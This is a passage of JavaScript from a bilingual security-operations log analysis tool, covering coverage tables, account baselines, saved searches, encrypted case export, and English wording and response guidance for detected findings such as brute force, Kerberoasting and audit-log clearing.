    const mejor = reglas.slice().sort((a, b) => a.falta.length - b.falta.length)[0];
    const estado = completas.length ? 'Cubierta' : (reglas.some((r) => r.falta.length < r.campos.length) ? 'Parcial' : 'No cubierta');
    return { t, reglas: reglas.map((r) => r.id), titulos: reglas.map((r) => (isUiEn() ? r.en : r.es)), falta: completas.length ? [] : mejor.falta, estado };
  }).sort((a, b) => a.t.localeCompare(b.t, 'en', { numeric: true }));
}
function renderCobertura() {
  const box = $('cobertura'); if (!box) return;
  if (!EVT.length) { box.innerHTML = `<p class="muted">${esc(L('Analiza un archivo para ver su cobertura.', 'Analyze a file to see its coverage.'))}</p>`; return; }
  const filas = coberturaCon(map);
  const cub = filas.filter((x) => x.estado === 'Cubierta').length;
  const estadoTxt = { 'Cubierta': L('Cubierta', 'Covered'), 'Parcial': L('Parcial', 'Partial'), 'No cubierta': L('No cubierta', 'Not covered') };
  const etiqueta = (k) => COV_LABEL[k] || tr((FIELDS[k] || { label: k }).label);
  const resumen = L(`${fmtN(cub)} de ${fmtN(filas.length)} técnicas son visibles con las columnas de este archivo.`, `${fmtN(cub)} of ${fmtN(filas.length)} techniques are visible with this file's columns.`);
  box.innerHTML = `<p>${esc(resumen)}</p><div class="table-wrap"><table><caption class="sr-only">${esc(L('Cobertura por técnica', 'Coverage by technique'))}</caption><thead><tr><th scope="col">${esc(L('Técnica', 'Technique'))}</th><th scope="col">${esc(L('Reglas', 'Rules'))}</th><th scope="col">${esc(L('Columnas que faltan', 'Missing columns'))}</th><th scope="col">${esc(L('Estado', 'Status'))}</th></tr></thead><tbody>${filas.map((x) => `<tr><td>${esc(x.t)} · ${esc(x.titulos[0])}</td><td>${esc(x.reglas.join(', '))}</td><td>${x.falta.length ? esc(x.falta.map(etiqueta).join(', ')) : '—'}</td><td><span class="chip">${esc(estadoTxt[x.estado])}</span></td></tr>`).join('')}</tbody></table></div>`;
}
/* Línea base por nombres: cuentas, IP y equipos con eventos en el archivo actual (sin ignorados). */
function entidadesActuales() {
  const u = new Set(), i = new Set(), h = new Set();
  EVT.forEach((e) => { if (e.ignored) return; if (e.user) u.add(e.user); if (e.ip) i.add(e.ip); const ho = hostOf(e); if (ho) h.add(ho); });
  return { users: [...u], ips: [...i], hosts: [...h] };
}
function renderBase() {
  const box = $('baseNuevas'); if (!box) return;
  const r = lsGet('baseRef', null);
  if (!r || !Array.isArray(r.users)) { $('baseInfo').textContent = 'Sin referencia guardada.'; box.innerHTML = ''; return; }
  $('baseInfo').textContent = `Referencia guardada el ${fmt(new Date(r.t))}: ${fmtN(r.users.length)} cuenta(s), ${fmtN(r.ips.length)} IP y ${fmtN(r.hosts.length)} equipo(s).`;
  if (!EVT.length) { box.innerHTML = ''; return; }
  const act = entidadesActuales();
  const nuevas = (cur, ref) => { const s = new Set(ref); return cur.filter((x) => !s.has(x)); };
  const grupos = [['Cuentas nuevas', nuevas(act.users, r.users)], ['IP nuevas', nuevas(act.ips, r.ips)], ['Equipos nuevos', nuevas(act.hosts, r.hosts)]];
  box.innerHTML = grupos.map(([t, l]) => `<h3>${t} <span class="muted">(${fmtN(l.length)})</span></h3><div>${chips(l.slice(0, 50))}${l.length > 50 ? `<span class="muted small"> y ${fmtN(l.length - 50)} más</span>` : ''}</div>`).join('');
}
/* Búsquedas guardadas: cuenta coincidencias en el archivo cargado (mismo criterio que el explorador, sin tocar la pantalla). */
function contarBusqueda(q) {
  const f = parseQuery(q.q || '');
  const relH = parseInt(q.rel, 10) || 0;
  const refT = TIMED.length ? +TIMED[TIMED.length - 1].ts : 0;
  const d1 = relH ? new Date(refT - relH * 3600000) : (q.from ? new Date(q.from + 'T00:00:00') : null);
  const d2 = relH ? null : (q.to ? new Date(q.to + 'T23:59:59') : null);
  return EVT.filter((e) => evMatch(e, f) && (!d1 || (!e.aprox && e.ts >= d1)) && (!d2 || (!e.aprox && e.ts <= d2)) && (!q.sev || (FLAG[e.id] && FLAG[e.id].sev === q.sev))).length;
}
let SAVED_DELTA = {};
/* Compara cada búsqueda guardada con el último análisis de este navegador y avisa de los eventos nuevos. */
function revisarBusquedas() {
  const prev = lsGet('sqCounts', {}) || {};
  const next = {}, nuevos = [];
  SAVED_DELTA = {};
  savedQ().forEach((q, i) => {
    const key = (q.name || '') + '|' + (q.q || '');
    let n = 0;
    try { n = contarBusqueda(q); } catch (e) { return; }
    next[key] = n;
    const d = prev[key] == null ? null : n - prev[key];
    SAVED_DELTA[i] = { n, d };
    if (d > 0) nuevos.push(`${q.name}: +${fmtN(d)}`);
  });
  lsSet('sqCounts', next);
  fillSavedQ();
  if (nuevos.length) toast(L('Búsquedas con eventos nuevos desde el último análisis: ', 'Searches with new events since the last analysis: ') + nuevos.join(' · '), 'warn', 6000);
}
function fillSavedQ(){
  const sel = $('qSaved'); if (!sel) return;
  const cur = sel.value;
  sel.innerHTML = '<option value="">—</option>' + savedQ().map((q, i) => {
    const s = SAVED_DELTA[i];
    const extra = s ? ` (${fmtN(s.n)}${s.d > 0 ? ', +' + fmtN(s.d) + ' nuevos' : ''})` : '';
    return `<option value="${i}">${esc(q.name)}${esc(extra)}</option>`;
  }).join('');
  sel.value = cur;
}
function applySavedQ(i){
  const q = savedQ()[i]; if (!q) return;
  $('q').value = q.q || ''; $('dRel').value = q.rel || ''; $('dFrom').value = q.from || ''; $('dTo').value = q.to || ''; $('sevSel').value = q.sev || '';
  expState.page = 0; renderExplorer();
}
function bindV18(){
  if (!$('dRel') || $('dRel').dataset.bound) return;
  $('dRel').dataset.bound = '1';
  $('dRel').addEventListener('change', () => { expState.page = 0; renderExplorer(); });
  $('qSave').onclick = () => {
    const name = (window.prompt('Nombre de la consulta:', '') || '').trim(); if (!name) return;
    const arr = savedQ(); arr.push({ name, q: $('q').value, rel: $('dRel').value, from: $('dFrom').value, to: $('dTo').value, sev: $('sevSel').value });
    lsSet('savedQ', arr); fillSavedQ(); toast('Consulta guardada.', 'ok');
  };
  $('qSaved').onchange = (e) => applySavedQ(e.target.value);
  $('qDel').onclick = () => { const i = $('qSaved').value; if (i === '') return; const arr = savedQ(); arr.splice(+i, 1); lsSet('savedQ', arr); fillSavedQ(); };
  fillSavedQ();
}

/* ---------- v19: cifrado de casos, atajos de teclado ---------- */
const utf8Bytes = (t) => Uint8Array.from(unescape(encodeURIComponent(t)), (c) => c.charCodeAt(0));
const bytesUtf8 = (u8) => { let s = ''; for (let i = 0; i < u8.length; i++) s += String.fromCharCode(u8[i]); return decodeURIComponent(escape(s)); };
const bytesB64 = (u8) => { let s = ''; for (let i = 0; i < u8.length; i++) s += String.fromCharCode(u8[i]); return btoa(s); };
const b64Bytes = (s) => Uint8Array.from(atob(s), (c) => c.charCodeAt(0));
async function deriveCaseKey(pass, salt){
  const base = await crypto.subtle.importKey('raw', utf8Bytes(pass), 'PBKDF2', false, ['deriveKey']);
  return crypto.subtle.deriveKey({ name:'PBKDF2', salt, iterations:250000, hash:'SHA-256' }, base, { name:'AES-GCM', length:256 }, false, ['encrypt', 'decrypt']);
}
async function cifrarCaso(txt, pass){
  const salt = crypto.getRandomValues(new Uint8Array(16));
  const iv = crypto.getRandomValues(new Uint8Array(12));
  const key = await deriveCaseKey(pass, salt);
  const ct = await crypto.subtle.encrypt({ name:'AES-GCM', iv }, key, utf8Bytes(txt));
  return { salt: bytesB64(salt), iv: bytesB64(iv), data: bytesB64(new Uint8Array(ct)) };
}
async function descifrarCaso(obj, pass){
  const key = await deriveCaseKey(pass, b64Bytes(obj.salt));
  const pt = await crypto.subtle.decrypt({ name:'AES-GCM', iv: b64Bytes(obj.iv) }, key, b64Bytes(obj.data));
  return bytesUtf8(new Uint8Array(pt));
}
async function caseExport(){
  if (!analyzed) { toast('Primero carga el archivo fuente del caso.', 'warn'); return; }
  const pass = ($('xCasePass') ? $('xCasePass').value : '') || '';
  const data = { formato:'soc-lens-caso', version:2, generado:new Date().toISOString(), fuente:srcName, sha256:FILE_HASH, dsKey:DS_KEY,
    triage:TRI, playbook:PB, notas:NOTES, marcas:MARKS, bitacora:AUDIT };
  const base = `caso_${String(srcName || 'caso').replace(/[^\w.-]+/g, '_')}`;
  if (pass) {
    if (pass.length < 8) { toast('La contraseña del caso debe tener al menos 8 caracteres.', 'warn', 6000); return; }
    if (!window.crypto || !crypto.subtle) { toast('Este navegador no permite cifrar el caso. Se exportará sin cifrar.', 'warn', 7000); }
    else {
      const c = await cifrarCaso(JSON.stringify(data), pass);
      download(`${base}.cifrado.json`, JSON.stringify({ formato:'soc-lens-caso-cifrado', version:3, dsKey:DS_KEY, fuente:srcName, sha256:FILE_HASH, ...c }, null, 2), 'application/json;charset=utf-8');
      auditLog('Caso exportado (cifrado)', srcName);
      toast('Caso cifrado guardado. Comparte la contraseña por un canal distinto al archivo.', 'ok', 7000);
      renderExtras();
      return;
    }
  }
  download(`${base}.json`, JSON.stringify(data, null, 2), 'application/json;charset=utf-8');
  auditLog('Caso exportado', srcName);
  toast('Caso guardado. Compártelo junto con el archivo fuente.', 'ok');
  renderExtras();
}
function atajosActivos(){ return ['dash','inc','grafo','explo','ent','mitre','ioc','triage','rep']; }
let lastFocusBeforeModal = null;
function bindFocoModal(){
  const m = $('modal'); if (!m || m.dataset.foco) return; m.dataset.foco = '1';
  const focusables = () => [...m.querySelectorAll('button, [href], input, select, textarea, [tabindex]:not([tabindex="-1"])')].filter((x) => !x.disabled && (x.offsetParent !== null || x === document.activeElement));
  new MutationObserver(() => {
    if (m.hidden) { if (lastFocusBeforeModal && lastFocusBeforeModal.focus) lastFocusBeforeModal.focus(); }
    else { lastFocusBeforeModal = document.activeElement; const f = focusables(); if (f.length) f[0].focus(); }
  }).observe(m, { attributes: true, attributeFilter: ['hidden'] });
  m.addEventListener('keydown', (ev) => {
    if (ev.key !== 'Tab') return;
    const f = focusables(); if (!f.length) return;
    const first = f[0], last = f[f.length - 1];
    if (ev.shiftKey && document.activeElement === first) { ev.preventDefault(); last.focus(); }
    else if (!ev.shiftKey && document.activeElement === last) { ev.preventDefault(); first.focus(); }
  });
}
function bindAtajos(){
  if (document.body.dataset.atajos) return;
  document.body.dataset.atajos = '1';
  document.addEventListener('keydown', (ev) => {
    const t = ev.target;
    if (ev.ctrlKey || ev.metaKey || ev.altKey) return;
    if (t && (/^(INPUT|TEXTAREA|SELECT)$/.test(t.tagName) || t.isContentEditable)) return;
    if (ev.key === 'Escape' && $('modal') && !$('modal').hidden) { $('modal').hidden = true; return; }
    if (ev.key === '/') { ev.preventDefault(); if (analyzed) { showTab('explo'); $('q').focus(); } return; }
    if (/^[1-9]$/.test(ev.key)) { const tab = atajosActivos()[+ev.key - 1]; if (tab && analyzed) showTab(tab); return; }
    if (ev.key === '?' && typeof helpModal === 'function') { ev.preventDefault(); helpModal(); }
  });
}

/* ---------- v21: capa de informe en inglés (solo se usa al generar el informe en inglés) ---------- */
const PLAN_EN = {
  'Kerberoasting': { imp: 'Theft of service-account credentials and access with their permissions.', i: 'identify the requesting account and the services requested.', c: 'reset the passwords of the affected service accounts.', r: 'move service accounts to AES and use long passwords.' },
  'Cifrado masivo de archivos': { imp: 'Data encryption, loss of availability and possible extortion.', i: 'identify the process that created the files and the first encrypted file.', c: 'isolate the host and disable the account used.', r: 'restore from verified backups and review how the attacker got in.' },
  'Persistencia por clave Run': { imp: 'Persistence that runs at every sign-in.', i: 'review the program the key points to and whether its installation was approved.', c: 'remove the entry if it is not justified.', r: 'check whether other hosts have the same entry.' },
  'Acceso a recurso administrativo': { imp: 'Lateral movement with administrative access to other hosts.', i: 'confirm which account and source accessed the share and which files were copied or run.', c: 'restrict administrative network access and isolate the source if it is not authorized.', r: 'review reuse of administrator credentials.' },
  'Transferencia grande de salida': { imp: 'Possible data leak to an external destination.', i: 'identify the destination, the process and the content sent.', c: 'block the destination if it is not authorized.', r: 'review data-egress controls and transfer limits.' },
  'Fuerza bruta': { imp:'Compromised accounts and unauthorized access to systems.', i:'review attempts by source and account and confirm whether any login succeeded.', c:'block or limit the source and force a password reset on the affected accounts.', r:'apply account lockout after failed attempts and enforce MFA.' },
  'Inicio sospechoso': { imp:'Unauthorized use of a legitimate account.', i:'confirm with the user or their manager whether the access was legitimate and review the session activity.', c:'suspend the session if not confirmed and change the password.', r:'define alerts for out-of-hours access and unusual locations.' },
  'Escalamiento': { imp:'Expanded control of the environment by an unauthorized account.', i:'verify whether each privilege change has an approved change ticket.', c:'revert unjustified privileges.', r:'restrict administration to dedicated accounts and audit privileged groups.' },
  'Comandos y procesos': { imp:'Code execution, persistence or data theft on the host.', i:'analyze the full command line, the parent process and related files.', c:'isolate the host if the execution is confirmed as malicious.', r:'apply application control and PowerShell monitoring.' },
  'Movimiento lateral': { imp:'Spread of the incident to other systems on the network.', i:'confirm whether the user administers those hosts and review the origin of the first session.', c:'isolate the affected hosts and restrict the accounts used.', r:'segment the network and limit administrative access between hosts.' },
  'Otras anomalías': { imp:'Undocumented automation or unauthorized activity.', i:'review which actions were performed in the flagged hour.', c:'confirm with the owner of the process or user.', r:'document automated processes and define behavior baselines.' },
  'Regla personalizada': { imp:'Activity matching a rule defined by the team.', i:'review the matched events.', c:'contain only if the activity is confirmed as unauthorized.', r:'review and tune the rule.' },
  'Comportamiento periódico': { imp:'Possible command-and-control communication.', i:'confirm whether a scheduled task or monitoring agent exists for that source.', c:'if not justified, isolate the host and review the process.', r:'document approved recurring tasks and monitor for unexpected intervals.' },
  'Posible exfiltración': { imp:'Possible data theft.', i:'confirm with the user why the files were accessed or copied that day.', c:'review destinations of the copied files and restrict removable media if needed.', r:'enable data-loss monitoring on sensitive shares.' },
  'Borrado de auditoría': { imp:'Loss of evidence and concealment of activity.', i:'confirm with the administrator whether the log clearing was planned.', c:'preserve the remaining logs and restrict who can clear them.', r:'forward security logs to a central, write-once store.' },
  'Cuenta de servicio interactiva': { imp:'Misuse of service credentials.', i:'identify who or what used the account interactively.', c:'change the password and limit the account permissions.', r:'restrict interactive logon for service accounts.' },
  'Cambio de contraseña fuera de horario': { imp:'Account takeover through password reset.', i:'verify with the help desk that the change was requested.', c:'lock the account until the request is verified.', r:'require ticket references for password resets.' }
};
const PLAYBOOK_EN = {
  'Fuerza bruta': ['Confirm whether the source is legitimate','Block or limit the IP at the firewall/VPN','Force a password reset on affected accounts','Review successful sessions after the attack','Validate account lockout and MFA'],
  'Inicio sospechoso': ['Confirm the session with the user','Review the source IP and location','Revoke active sessions','Change the password','Review activity performed during the session'],
  'Escalamiento': ['Verify an approved change ticket','Revert unauthorized group memberships','Review account activity after the change','Audit privileged groups'],
  'Comandos y procesos': ['Isolate the host','Capture the parent process and related files','Decode or analyze the command line','Look for persistence (scheduled tasks, Run keys)','Reset exposed credentials'],
  'Movimiento lateral': ['Validate whether the administration is legitimate','Isolate the affected hosts','Restrict the accounts used','Review credential reuse'],
  'Otras anomalías': ['Confirm whether it is a scheduled process','Review actions in the flagged hour','Document as a false positive if applicable']
};
const RECS_EN = [
  'Force a password reset and review MFA on accounts with High or Critical findings.',
  'Verify in the change system whether the privilege escalations were authorized.',
  'Review the involved hosts with EDR and look for additional persistence.',
  'Limit remote and administrative access from unexpected sources.',
  'Preserve the original logs as evidence before any remediation.',
  'Document exclusions to reduce recurring false positives.'
];
const CAT_EN = { 'Barrido de red':'network sweep', 'Kerberoasting':'Kerberoasting','Cifrado masivo de archivos':'mass file encryption','Persistencia por clave Run':'Run-key persistence','Acceso a recurso administrativo':'administrative share access','Transferencia grande de salida':'large outbound transfer', 'Fuerza bruta':'brute-force login attempts', 'Inicio sospechoso':'suspicious sign-ins', 'Escalamiento':'privilege escalation', 'Comandos y procesos':'suspicious command execution', 'Movimiento lateral':'lateral movement', 'Otras anomalías':'anomalous activity', 'Regla personalizada':'custom rule match', 'Comportamiento periódico':'periodic (possible beaconing) activity', 'Posible exfiltración':'possible data exfiltration', 'Borrado de auditoría':'audit log clearing', 'Cuenta de servicio interactiva':'interactive service account use', 'Cambio de contraseña fuera de horario':'out-of-hours password changes' };
const EXPL_EN = {
  'Kerberoasting': () => 'Service tickets were requested with RC4 encryption. Attackers use them to crack service-account passwords offline. Confirm who requested them.',
  'Cifrado masivo de archivos': () => 'Many files were renamed with an encryption extension within a few minutes on the same host. This is the typical ransomware pattern: isolate the host now.',
  'Persistencia por clave Run': () => 'A key that starts programs at sign-in was changed. It may be a legitimate install or a way to keep access.',
  'Acceso a recurso administrativo': () => 'Administrative shares (ADMIN$ or C$) were accessed over the network. Lateral-movement tools use them; confirm the access was authorized.',
  'Transferencia grande de salida': () => 'A host sent a large amount of data to a public address in a single connection. It may be a legitimate backup or data leaving the network.',
  'Fuerza bruta': (ip) => `Someone tried to log in many times with wrong passwords from ${ip}. If any attempt succeeded, the account may be compromised.`,
  'Inicio sospechoso': () => 'Accounts were accessed at unusual hours or from unusual sources. It may be legitimate; confirm it with the user.',
  'Escalamiento': () => 'Administrator permissions were granted to an account. If no one authorized it, that account could control more systems.',
  'Comandos y procesos': () => 'Commands were run that attackers commonly use to take control or delete backups. The host needs review.',
  'Movimiento lateral': () => 'The same account connected to several hosts in a short time. This may indicate someone moving across the network.',
  'Comportamiento periódico': () => 'A host connects at regular intervals. It may be a legitimate program or malware checking in with its controller.',
  'Posible exfiltración': () => 'An account accessed or copied far more files than usual. Confirm whether that was necessary.',
  'Otras anomalías': () => 'Activity outside the normal pattern was observed. It needs review.',
  'Regla personalizada': (ip, f) => `A rule defined by the team matched: ${f.title}.`,
  'Borrado de auditoría': () => 'The security audit log was cleared. This is often done to hide activity and must be confirmed.',
  'Cuenta de servicio interactiva': () => 'A service account started an interactive session. Service accounts should not log on this way.',
  'Cambio de contraseña fuera de horario': () => 'A password was changed outside business hours. It may be legitimate; verify it with the help desk.'
};
function explicacionSimpleEn(f){
  const ip = (f.ips && f.ips[0]) || 'an unknown source';
  const fn = EXPL_EN[f.cat];
  return fn ? fn(ip, f) : 'Requires review.';
}
function incidentTitleEn(inc){
  const top = inc.findings && inc.findings[0];
  const what = top ? (CAT_EN[top.cat] || 'security activity') : 'security activity';
  return `Incident: ${what.charAt(0).toUpperCase() + what.slice(1)}`;
}

/* ---------- v22: títulos y descripciones de hallazgos en inglés (se generan desde los datos, sin tocar la detección) ---------- */
// Fila del CSV de hallazgos: con la interfaz en inglés, criticidad, categoría, título y estado salen en inglés.
function csvFindingRow(f) {
  const en = isUiEn();
  const sev = en ? ((I18N.en.sevs || {})[f.sev] || f.sev) : f.sev;
  const cat = en ? (CAT_EN[f.cat] || f.cat) : f.cat;
  const title = en ? findingEn(f).title : f.title;
  const estado = en ? tr(estadoFinding(f.key)) : estadoFinding(f.key);
  return [f.id, sev, cat, title, f.mitre.join(' '), f.evidenceTotal, estado, (TRI[f.key] || {}).nota || ''];
}
function findingEn(f){
  const n = f.evidenceTotal || 0, ip = (f.ips && f.ips[0]) || 'unknown source', users = (f.users || []).slice(0, 4).join(', ') || 'unidentified accounts', hosts = (f.hosts || []).slice(0, 4).join(', ') || 'unidentified hosts';
  const T = {
    'Fuerza bruta': { title: `Failed sign-ins from ${ip}`, desc: `${n} failed sign-in attempt(s). Accounts affected: ${users}.`, just: f.exito ? `There are successful sign-ins from the same source or the same accounts within 30 minutes after the burst, which suggests access may have been obtained.` : 'Burst of failed attempts with no successful sign-in afterwards in the records.', acc: f.exito ? 'Validate the successful session, force a password reset and review subsequent activity.' : 'Block or limit the source and verify whether it is a legitimate user.' },
    'Inicio sospechoso': { title: /cuentas/.test(f.title) ? `Source ${ip} used by several accounts` : 'Sign-ins outside business hours', desc: `${n} event(s). Accounts: ${users}.`, just: 'Unusual hours or sources do not confirm an attack alone; they must be checked against the user activity.', acc: 'Confirm with the user or their manager whether the access was legitimate.' },
    'Escalamiento': { title: 'Privilege or group membership changes', desc: `${n} event(s) related to privileges. Accounts: ${users}.`, just: 'Privilege assignments and administrative group changes are indicators of escalation. Some events are normal, so each one must be validated.', acc: 'Verify each change against an approved change ticket.' },
    'Comandos y procesos': { title: ruleTitleEn(f.title), desc: `${n} event(s) match the pattern. Hosts: ${hosts}.`, just: 'The command line matches a pattern linked to this technique. It is an indicator, not a confirmation; it may be legitimate administration.', acc: f.accion || 'Review the full command line and the parent process.' },
    'Movimiento lateral': { title: `Sessions across several hosts in one hour`, desc: `${n} event(s) across ${hosts}.`, just: 'One account with sessions on several hosts in a short time may indicate lateral movement, or legitimate administration or a service account.', acc: 'Validate whether the user administers those hosts; if not, review the origin of the first session.' },
    'Otras anomalías': { title: f.title && /IP/.test(f.title) ? `Repeated activity from ${ip}` : (f.title && /fuera de horario/.test(f.title) ? 'Activity peak outside business hours' : 'Abnormal event volume for an account'), desc: `${n} event(s) flagged against the baseline.`, just: 'Behavior exceeds the normal pattern. It may be a legitimate automated process.', acc: 'Review the actions in that period and whether they match a scheduled process.' },
    'Patrón de uso inusual': { title: ruleTitleEn(f.title), desc: `${n} sign-in(s) outside the account's usual pattern.`, just: 'The account does not normally use that host or hour. It may be a change of role or an attacker using stolen credentials; confirm it with the user.', acc: 'Confirm with the user or manager whether that host or hour was used. If not, reset the password and review the host.' },
    'Regla personalizada': { title: ruleTitleEn(f.title), desc: `${n} event(s) matched the rule.`, just: 'Matches the conditions defined by the analyst.', acc: f.accion || 'Review the matched events.' },
    'Comportamiento periódico': { title: `Periodic activity from ${ip}`, desc: `${n} event(s) at regular intervals. Accounts: ${users}.`, just: 'Regular intervals may be a scheduled task or monitoring, or a program that checks in with a controller (beaconing). The evidence is indicative.', acc: 'Confirm whether a scheduled task or monitoring agent exists for that source.' },
    'Posible exfiltración': { title: ruleTitleEn(f.title), desc: `${n} access, copy or download event(s) that day.`, just: 'Far more file access than the account usually shows. It may be a legitimate backup; it is compared against that account\'s own baseline.', acc: 'Confirm with the user why the files were accessed and where they were copied.' },
    'Kerberoasting': { title: 'RC4 Kerberos service-ticket requests', desc: `${n} service-ticket request(s) with RC4 (0x17). Accounts: ${users}.`, just: 'Kerberoasting requests service tickets encrypted with RC4 so the password can be cracked offline. Some legacy applications still use RC4, so confirm before concluding.', acc: 'Identify the requesting account and services. If not legitimate, reset the affected service-account passwords and move them to AES.' },
    'Cifrado masivo de archivos': { title: `Mass file encryption on ${hosts}`, desc: `${n} event(s) on ${hosts}: files renamed with an encryption extension.`, just: 'Many files renamed with an encryption extension within minutes is the typical ransomware pattern.', acc: 'Isolate the host now, preserve evidence and check backups before restoring.' },
    'Persistencia por clave Run': { title: 'Run-key persistence change', desc: `${n} event(s) on CurrentVersion\\Run keys, which start programs at sign-in.`, just: 'Run keys start a program at every sign-in and are a common way to keep access. Legitimate installers also use them.', acc: 'Review the program the key points to and remove it if no approved installation explains it.' },
    'Acceso a recurso administrativo': { title: 'Administrative share access over SMB', desc: `${n} access(es) to ADMIN$ or C$ on ${hosts}.`, just: 'ADMIN$ and C$ are used by lateral-movement tools to copy and run programs remotely. Administrators also use them, so confirm the access.', acc: 'Confirm with the administrator that the account and source are authorized. Review files copied or executed on the target hosts.' },
    'Transferencia grande de salida': { title: 'Large transfer to a public IP address', desc: `${n} connection(s) of 50 MB or more to public addresses. Hosts: ${hosts}.`, just: 'A single connection of 50 MB or more to a public address can be data exfiltration. Legitimate cloud backups and uploads look similar.', acc: 'Identify the destination and the process that sent the data. Check whether the destination is authorized.' },
    'Borrado de auditoría': { title: 'Security audit log was cleared', desc: `${n} log-clearing event(s) (Event ID 1102).`, just: 'Clearing the audit log is a common way to hide activity. It may be planned maintenance, so it must be confirmed.', acc: 'Confirm with the administrator whether the clearing was planned. Preserve the remaining logs.' },
    'Cuenta de servicio interactiva': { title: 'Service account used for interactive sign-in', desc: `${n} interactive sign-in(s) (console or remote desktop) by service accounts.`, just: 'Service accounts run automated processes and should not log on interactively. It is a frequent sign of credential misuse.', acc: 'Confirm who or what used the account. If not justified, reset its password and limit its permissions.' },
    'Barrido de red': { title: /Escaneo de puertos/.test(f.title) ? (/exterior/.test(f.title) ? `Port scan from outside: ${ip}` : `Port scan from the internal network: ${ip}`) : (/exterior/.test(f.title) ? `Network sweep from outside: ${ip}` : `Network sweep from the internal network: ${ip}`), desc: `${n} blocked connection(s) to several destinations.`, just: 'A source that tries many destinations is looking for services. It is an indicator: it may be an authorized scanner.', acc: f.accion || 'Review the source.' },
    'Cambio de contraseña fuera de horario': { title: 'Password changes outside business hours', desc: `${n} password change(s) or reset(s) outside business hours.`, just: 'A password change out of hours may be urgent maintenance or an attacker taking over an account. It must be validated against the support process.', acc: 'Verify with the help desk that the change was requested by the user or authorized support.' }
  };
  const t = T[f.cat];
  if (!t) return { title: trC(f.title), desc: trC(f.desc), justification: trC(f.justification), accion: trC(f.accion) };
  return { title: t.title, desc: t.desc, justification: t.just, accion: trC(t.acc) };
}

/* ---------- v27: línea base medida en horas (mínimo 3 horas y 3 inicios de sesión) ---------- */
const horaKey = (d) => fmt(d).slice(0, 13);
const PERFIL_MAX_HORAS = 2000;     // horas guardadas por cuenta
function perfilGet(){ const p = lsGet('perfil', {}); return p && typeof p === 'object' && !Array.isArray(p) ? p : {}; }
function detectPatrones(list){
  const out = [];
  const valid = list.filter((e) => e.user && e.ts && !e.aprox && e.isOk);
  if (!valid.length) return out;
  const P = perfilGet();
  const curHoras = new Set(valid.map((e) => horaKey(e.ts)));
  const byUser = {};
  valid.forEach((e) => { (byUser[e.user] = byUser[e.user] || []).push(e); });
  Object.entries(byUser).forEach(([user, evs]) => {
    const H = P[user] || {};
    // historial: solo horas de archivos anteriores (excluye las del archivo actual, así es idempotente)
    const prev = Object.keys(H).filter((k) => !curHoras.has(k));
    const inicios = prev.reduce((a, k) => a + (H[k].n || 0), 0);
    if (prev.length >= CFG.perfilMinHoras && inicios >= CFG.perfilMinInicios) {
      const knownHosts = new Set(); const usedHour = Array(24).fill(false);
      prev.forEach((k) => { (H[k].h || []).forEach((x) => knownHosts.add(x)); usedHour[+k.slice(11, 13)] = true; });
      const newHost = evs.filter((e) => e.host && !knownHosts.has(e.host));
      const oddHour = prev.length >= CFG.perfilMinHorasHorario ? evs.filter((e) => !usedHour[e.ts.getHours()]) : [];
      const equipos = [...new Set(newHost.map((e) => e.host))].slice(0, 5).join(', ');
      if (newHost.length) out.push(mkFinding({
        cat: 'Patrón de uso inusual', tactic: 'Initial Access', mitre: ['T1078'], sev: oddHour.length ? 'Alto' : 'Medio',
        title: `Cuenta ${user} en equipo no habitual`,
        desc: `${newHost.length} inicio(s) en equipo(s) que la cuenta no usó en ${prev.length} hora(s) de historial: ${equipos}.${oddHour.length ? ` ${oddHour.length} de ellos a una hora en la que la cuenta nunca había iniciado sesión.` : ''}`,
        justification: 'La cuenta suele usar otros equipos. Puede tratarse de un cambio de puesto o de una sesión de un atacante con credenciales robadas; debe confirmarse con el usuario.',
        accion: 'Confirmar con el usuario o su gerente si usó ese equipo. Si no lo reconoce, cambiar la contraseña y revisar el equipo.'
      }, newHost));
      else if (oddHour.length) out.push(mkFinding({
        cat: 'Patrón de uso inusual', tactic: 'Initial Access', mitre: ['T1078'], sev: 'Medio',
        title: `Inicio de sesión a una hora inusual para ${user}`,
        desc: `${oddHour.length} inicio(s) a horas en las que la cuenta no había iniciado sesión en ${prev.length} hora(s) de historial.`,
        justification: 'La cuenta no tiene actividad histórica a esa hora. Puede ser un turno nuevo o un acceso no autorizado.',
        accion: 'Confirmar con el usuario si ese horario es habitual para su trabajo.'
      }, oddHour));
    }
    // Actualizar el historial con las horas de este archivo (sobrescribe si se analiza de nuevo)
    const byHour = {};
    evs.forEach((e) => {
      const k = horaKey(e.ts);
      const b = byHour[k] || (byHour[k] = { n: 0, h: new Set() });
      b.n++; if (e.host) b.h.add(e.host);
    });
    Object.entries(byHour).forEach(([k, b]) => { H[k] = { n: b.n, h: [...b.h].slice(0, 50) }; });
    const keep = Object.keys(H).sort().slice(-PERFIL_MAX_HORAS);
    const trimmed = {}; keep.forEach((k) => { trimmed[k] = H[k]; });
    P[user] = trimmed;
  });
  lsSet('perfil', P);
  return out;
}

/* ---------- v28: triage con tiempos y responsable ---------- */
function plazosH(){ return { 'Crítico': CFG.plazoCritico, 'Alto': CFG.plazoAlto, 'Medio': CFG.plazoMedio, 'Bajo': CFG.plazoBajo }; }
function sellarDeteccion(){
  const now = new Date().toISOString(); let cambio = false;
  FINDINGS.forEach((f) => {
    const t = TRI[f.key];
    if (!t || !t.detectado) { TRI[f.key] = { ...(t || {}), detectado: now }; cambio = true; }
  });
  if (cambio) saveTriageSoon();
}
function marcarTiempos(key){
  const t = TRI[key]; if (!t) return;
  if (CERRADOS.includes(t.estado)) { if (!t.cerrado) t.cerrado = new Date().toISOString(); }
  else delete t.cerrado;
}
function fmtDur(ms){
  const h = ms / 3600000;
  if (h < 1) return Math.max(1, Math.round(ms / 60000)) + ' min';
  if (h < 48) return Math.round(h) + ' h';
  return Math.round(h / 24) + ' días';
}
function plazoHtml(f, t){
  if (CERRADOS.includes(t.estado || 'Nuevo')) {
    const dur = t.cerrado && t.detectado ? new Date(t.cerrado) - new Date(t.detectado) : null;
    return `<span class="muted small">${dur != null ? (isUiEn() ? 'Closed in ' : 'Cerrado en ') + fmtDur(dur) : tr('Cerrado')}</span>`;
  }
  if (!t.detectado) return '<span class="muted small">—</span>';
  const restante = plazosH()[f.sev] * 3600000 - (Date.now() - new Date(t.detectado));
  return restante >= 0
    ? `<span class="badge">${isUiEn() ? 'Due in ' : 'Vence en '}${fmtDur(restante)}</span>`
    : `<span class="badge ${f.sev}"><b>${isUiEn() ? 'Overdue by ' : 'Vencido hace '}${fmtDur(-restante)}</b></span>`;
}
function actualizarPlazo(key){
  const f = FINDINGS.find((x) => x.key === key); const cel = document.querySelector(`[data-plazo="${String(key).replace(/"/g, '\\"')}"]`);
